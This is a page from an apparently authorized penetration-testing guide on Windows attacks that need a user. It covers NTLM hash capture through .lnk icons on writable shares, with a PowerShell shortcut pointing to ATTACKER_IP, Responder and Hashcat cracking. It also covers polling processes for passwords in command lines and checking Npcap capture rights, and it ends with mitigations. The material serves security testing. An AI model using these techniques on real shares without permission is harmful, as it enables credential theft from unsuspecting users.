[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Other techniques

# Attacks that need a user

| Reference | Details |
|---|---|
| **Summary** | Files on a writable share make other users send their login hash. |
| **Impact** | Disclosure of NTLM challenge responses, which can be tested offline or relayed. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-732](https://cwe.mitre.org/data/definitions/732.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | Responder, Hashcat |
| **Remediation** | Remove write access to shared folders and block outgoing SMB. |
| **Practice** | 3 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

Windows Explorer loads icons when a folder opens. If an icon points to another host, Explorer connects to it and sends an NTLM response. Only write access to a visited folder is needed. Updates have changed the behavior of some file types, so results differ between versions.

## Why it works

When Windows opens a network path, it logs in automatically with the present user. The user sees nothing. A file that points to a server of the tester starts this login as soon as Explorer shows the folder.

| File type | Setting that points to the server | Note |
|---|---|---|
| `.scf` | `IconFile` | Does not work reliably on Windows Server 2019 and later |
| `.lnk` | Icon or target path | Works on more versions |

An `@` at the start of the file name places the file at the top of the list, so Explorer reads it first.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Check a writable share</b></summary>

**Goal:** Prove that a writable share exposes other users.

**Method:** Place a shortcut that points to your test machine, with approval.

**Steps**

1. Confirm write access with an empty text file, then delete it.
2. Agree on the folder and time with the client.
3. Start a listener on your machine:

```bash
sudo responder -I eth0
```

4. Create a shortcut whose icon points to your machine:

```powershell
$w = New-Object -ComObject WScript.Shell
$s = $w.CreateShortcut("C:\Test\test.lnk")
$s.TargetPath = "C:\Windows\notepad.exe"
$s.IconLocation = "\\ATTACKER_IP\share\icon.ico"
$s.Save()
```

5. Copy it to the folder and open the folder with a test account.
6. Record the user name and the time. Remove the file at once.

</details>

<details>
<summary><b>Test 2: Watch for passwords in processes</b></summary>

**Goal:** Find scheduled commands that contain passwords.

**Method:** Compare the list of command lines over time.

**Steps**

1. Run this for the agreed time:

```powershell
while($true){ $a=Get-CimInstance Win32_Process | Select -Expand CommandLine; Start-Sleep 1; $b=Get-CimInstance Win32_Process | Select -Expand CommandLine; Compare-Object $a $b }
```

2. Stop it with `Ctrl+C` and mask any password you record.

</details>

<details>
<summary><b>Test 3: Review network capture rights</b></summary>

**Goal:** Find out whether normal users can record network traffic.

**Method:** Check whether Npcap is open to all users, then record for a short time.

**Steps**

1. Look for Wireshark and Npcap in the list of programs. During installation, access is not limited to administrators unless an option is selected.
2. With approval, record traffic for the agreed time.
3. Look for protocols without encryption, such as FTP, HTTP and LDAP.
4. Delete the file after the report is accepted.

</details>

## Reading the results

- Responder shows the client address, the user name and a NetNTLMv2 response. Test it offline with Hashcat mode `5600`.
- A captured response proves two weaknesses: the share is writable and outgoing SMB is allowed.
- In the process monitor, `=>` marks a new command line and `<=` marks one that ended.

## Mitigation

- Remove write access for large groups.
- Block outgoing SMB at the firewall and limit NTLM.
- Require SMB signing.

---

Previous: [Restricted desktop breakout](23-restricted-desktop.md) | Next: [Other techniques](25-misc-techniques.md)
